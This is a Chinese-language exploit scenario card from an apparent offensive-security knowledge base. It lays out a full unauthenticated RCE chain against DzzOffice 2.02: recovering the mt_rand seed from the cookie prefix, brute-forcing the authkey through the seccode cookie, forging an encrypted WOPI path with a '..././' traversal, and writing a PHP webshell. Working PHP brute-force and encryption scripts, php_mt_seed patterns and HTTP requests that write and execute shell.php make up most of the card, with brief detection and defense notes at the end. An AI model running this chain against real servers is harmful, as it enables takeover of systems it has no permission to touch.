---
id: crypto-prng-dzzoffice-authkey-mt-seed-recovery-file-write-rce
title: DzzOffice/Discuz authkey 恢复链：可见 cookie 前缀反推 mt_rand 种子，爆破 24 位前缀后用 authcode 加密 path 任意文件写入 RCE
type: scenario
domain: crypto
path: crypto/prng
technique: mt-rand-seed-recovery-from-cookie-prefix-authkey-file-write
aliases:
- DzzOffice 前台 RCE
- Discuz authkey 恢复
- php_mt_seed cookie 前缀
- mt_rand 种子爆破 authkey
- authcode 加密 path 文件写入
- WOPI PUTFile 任意文件写
tags:
- prng
- mt19937
- seed-recovery
- php
- discuz
- dzzoffice
- authkey
- authcode
- file-write
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V811
  verified_at: '2026-11-15T11:17:42+08:00'
  notes: 已对照原文与19张截图核对：图01 DzzOffice 2.02；图04 安装成功后需删除 install/index.php；图05 开启用户登录验证码；图06 固定 seed 复现同序列；图07 cookie 前缀 gGyk 与 seccodeST09ZLe0 密文；图08 php_mt_seed Found 311；图09 候选后缀尝试；图10-14 WOPI index.php action=contents POST→WOPI::PUTFile→file_get_contents('php://input')→IO::SetFileContent→clean 替换 \n/\r/../→..././ 残留 ../→initIO 按 disk 前缀实例化；图15 path 密文、16 写入返回 200、17 访问 shell.php 得 phpinfo（PHP 5.4.45）；图18/19 logging.php include route_file 受 IN_DZZ 保护，属未打通线索，skip 合理。crypto/prng 路径经 path-check 确认存在且最贴切（种子恢复为链条钥匙）；与 crypto-prng-php-mt-srand-time-prefix-seed-prediction（时间种子直接复现）为不同机制，dedup 判 new，dedup_review 成立。修正一处边界表述：mt_rand(0,61) 取值实现随 PHP 版本可能不同，需与目标版本匹配。原文只给环境版本 2.02、无受影响区间，不设 affected_versions。未在本机复现。
---

## 一句话结论

DzzOffice（大量复用 Discuz 代码，原文环境为 DzzOffice 2.02）安装时用未重新播种的 `mt_rand()` 同时生成 `authkey` 的 10 位随机后缀与 4 位 Cookie 前缀；Cookie 前缀在任意响应中可见，可用 `php_mt_seed` 反推出 mt_rand 种子并重建 authkey 后缀，再借登录验证码 Cookie 中已知明文的 `authcode` 密文爆破 authkey 前 6 位（24 bit），最终得到完整 `authkey`；用它加密 WOPI 接口的 `path` 参数（`..././` 绕过一次 `../` 替换），即可把 POST body 写到 Web 根目录形成 webshell，前台未授权 RCE。

## 原理

- **随机数同源**：`install/index.php` 中 `$authkey = substr(md5(SERVER_ADDR.HTTP_USER_AGENT.dbhost.dbuser.dbpw.dbname.pconnect.substr(timestamp,0,6)), 8, 6) . random(10);`，随后 `cookiepre = random(4).'_'`。两次 `random()` 都调用 `mt_rand(0,61)` 且不 `mt_srand`，同一进程内由同一个（自动播种的）种子决定整个输出序列。
- **Cookie 前缀泄漏序列位置**：Cookie 名前缀就是 `random(4)` 的输出，每个响应 `Set-Cookie` 都能看到。安装时先调用 `random(10)`（authkey 后缀）再调用 `random(4)`（Cookie 前缀），因此“前 10 个字符任意 + 后 4 个字符精确等于已知前缀”的约束可以交给 `php_mt_seed` 反查种子：把 10 个字符写成 0-61 的范围，把 4 个已知字符写成精确值（如 `0 61`×10 后跟 `42 42 0 61 6 6 0 61 60 60 0 61 46 46 0 61`），即可枚举出少量候选种子（原文环境 311 个）。
- **重建 authkey 后缀**：对每个候选种子 `mt_srand(seed)`，依次取 `random(10)` 与 `random(4)`，用 `random(4)==cookie前缀` 过滤后，`random(10)` 就是 authkey 的后 10 位。
- **爆破 authkey 前 6 位**：前 6 位是 md5 截取的十六进制串，但随机后缀已知，只剩 16^6 = 2^24 空间。验证 oracle 来自验证码：开启登录验证码后，`core/function/function_seccode.php` 会把 `authcode(strtoupper(seccode)."\t".(TIMESTAMP-180)."\t".idhash."\t".FORMHASH, 'ENCODE', authkey)` 写入名为 `seccode<idhash>` 的 Cookie。攻击者拿该密文与已知的 seccode、idhash 做 `authcode_decode` 尝试，解密结果包含 `"\t<seccode>\t"` 即命中正确的 6 位前缀，得到完整 `authkey`（原文结果 `3ccd48TRC0BU9NnD`）。因此安装后必须开启用户登录验证码，否则拿不到这个校验密文。
- **authkey 的用途**：与 Discuz 相同，`authkey` 是 `authcode()` 流加密的密钥；业务里大量用 `dzzdecode()` 解密请求参数（path、url 等）。掌握 authkey 即可伪造任意加密参数。
- **任意文件写**：`core/api/wopi/index.php` 在 `action=contents` 且 `REQUEST_METHOD=POST` 时调 `Wopi::PUTFile($path)`：`file_get_contents('php://input')` 作为内容，`IO::SetFileContent($path, $content, true)` 落盘；`path` 由 GET 传入并经 `authcode` 解密（因此需要 authkey）。`IO::SetFileContent` → `self::clean($path)` 仅一次性 `str_replace(['\n','\r','../'], '', $path)`，`..././` 被删掉一个 `../` 后恰好剩下 `../`，实现目录穿越；`initIO` 按 `disk::` 前缀实例化 `io_dzz` 处理器并写入目标路径。
- **落点**：把 path 设为 `disk::..././..././..././shell.php`（相对 Web 根逐级上跳），正文写入 `<?php ... ?>`，随后访问 `/shell.php` 即执行。

## 触发条件

- 目标为使用 Discuz 系 `random()`/`authcode()` 的 DzzOffice（原文 2.02），安装时生成的 authkey 与 cookie 前缀来自同一 mt_rand 序列且未被重新播种。
- 应用可正常访问并返回带 Cookie 前缀的响应；登录验证码已开启，登录页可获取 `seccode<idhash>` Cookie 密文（否则缺少 authkey 前缀的验证 oracle）。
- `core/api/wopi/index.php` 可达（WOPI 接口默认存在），且 `path` 参数经 `authcode` 解密后进入 `IO::SetFileContent`。
- PHP 进程对 Web 目录有写权限（默认安装常见）。

## 利用步骤

1. 访问任意页面，记录 `Set-Cookie` 中的 4 位 Cookie 名前缀（如 `gGyk_2132_...`）。
2. 生成 `php_mt_seed` 模式：10 个字符用范围 `0 61`，4 个已知字符用其字符集下标精确匹配；运行 `php_mt_seed <pattern> > seed.txt`，得到候选种子。
3. 用 PHP 脚本遍历 `seed.txt`：`mt_srand(seed)` → `authkey=random(10)` → 若 `random(4)==cookie前缀`，则保留该 authkey 后缀，并对其前缀枚举 `0x000000`–`0xffffff`（字符集 `1234567890abcdef`），用 `authcode_decode(seccodeCookieValue, 6位+后缀)` 校验结果是否包含 `"\t<seccode>\t"`；命中即得到完整 authkey。
4. 用 authcode 加密目标路径：`path = base64_encode(authcode_config("disk::..././..././..././shell.php", md5(authkey), 'ENCODE'))`（key 处理需与目标 `dzzdecode` 一致，原文用下述脚本验证通过）。
5. 发送 `POST /dzz/core/api/wopi/index.php?access_token=1&action=contents&path=<加密path>`，body 为 PHP 代码；服务端解密 path 后写入 Web 目录。
6. 访问 `/dzz/shell.php`（或按上跳层级对应的 Web 根路径）执行代码。

## PoC

`php_mt_seed` 模式（原文以 Cookie 前缀 `gGyk` 为例）：

```text
0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 0 61 42 42 0 61 6 6 0 61 60 60 0 61 46 46 0 61
```

种子过滤与前缀爆破（核心逻辑，原文 PHP 脚本节选）：

```php
<?php
$pre = 'gGyk';
$seccode = substr('gGyk_2132_seccodeST09ZLe0', -8);       // cookie 名中的 idhash 后缀
$string = '<seccode Cookie 的密文值>';
foreach (file('seed.txt') as $line) {
    if (preg_match('/= (\d+) /', $line, $m)) {
        mt_srand(intval($m[1]));
        $suffix = random(10);            // authkey 后 10 位
        if (random(4) == $pre) {         // 与可见 cookie 前缀比对
            // 对 6 位十六进制前缀枚举，用 authcode_decode 校验密文
            for ($i = 0; $i < 0x1000000; $i++) {
                $key = substr(sprintf('%06x', $i), 0, 6) . $suffix;
                if (strpos(authcode_decode($string, $key), "\t$seccode\t") !== false) {
                    echo "authkey found: $key"; exit;
                }
            }
        }
    }
}
```

加密 path 并写入：

```php
// authcode_config 为原文复刻的 Discuz authcode ENCODE 实现
echo base64_encode(authcode_config("disk::..././..././..././shell.php", md5('3ccd48TRC0BU9NnD'), 'ENCODE'));
```

```http
POST /dzz/core/api/wopi/index.php?access_token=1&action=contents&path=<加密path> HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 18

<?php phpinfo();?>
```

```http
POST /dzz/shell.php HTTP/1.1
Host: localhost
Content-Length: 18

<?php phpinfo();?>
```

## 变体与关联

- 同源 PRNG 思路：[[crypto-prng-php-mt-srand-time-prefix-seed-prediction]]（时间种子直接可算，本卡是未知种子经已知输出反查）、[[crypto-prng-mt19937-untemper-state-recovery-predict]]（输出恢复内部状态）。
- Discuz 生态：任何复用 `random()`→authkey/cookiepre、`authcode()` 加解密参数的系统都可套用；先找“会回显同一 PRNG 输出”的可见字段，再找“已知明文可验证 authkey”的 oracle。
- 文件写变体：`dzzdecode()` 的其他可控参数（下载/预览/上传路径）也可能进入文件操作；WOPI 之外可审计 `core/api/wopi/index.php` 的 `PUTFile` 调用链。
- 边界：MT19937 原始状态序列同种子一致，但 `mt_rand(0,61)` 的区间取值实现随 PHP 版本（尤其 7.1 前后）可能不同，php_mt_seed 与爆破脚本需与目标 PHP 版本实现匹配（原文环境 PHP 5.4.45）；若安装脚本未保留安装时序列、Cookie 前缀被改、验证码未开启、WOPI 接口被移除或 Web 目录不可写，本链不成立。原文提及 `user/login/logging.php` 的 `include $_GET['route_file']` 受 `defined('IN_DZZ')` 保护，未打通，仅作线索不纳入。

## 检测与防御

- 检测：大量 404/登录请求与异常的 `php_mt_seed` 相关 UA/频率；登录验证码 Cookie `seccode*` 在短时间内被反复请求；WOPI 接口出现 `action=contents` 的 POST 且 `path` 为长 Base64 高熵串；Web 根目录出现新 PHP 文件（内容来自请求 body）。
- 防御：安装后随机数统一用 `random_bytes()`/`openssl_random_pseudo_bytes()` 并显式播种（`mt_srand(random_int())` 或直接换 CSPRNG）；authkey 使用 32 字节随机值；`authcode` 加密参数配合签名/过期与会话绑定；升级/修补 WOPI 与 `IO::SetFileContent` 的路径处理（规范化后校验真实路径必须位于数据目录，禁止 `..././` 等替换残留下跳）。
- 加固：Web 目录对 PHP 进程只读（上传/数据目录单独挂载且禁止执行）；关闭不必要的 WOPI 接口；开启验证码以外的登录防护并监控 authkey 相关异常。
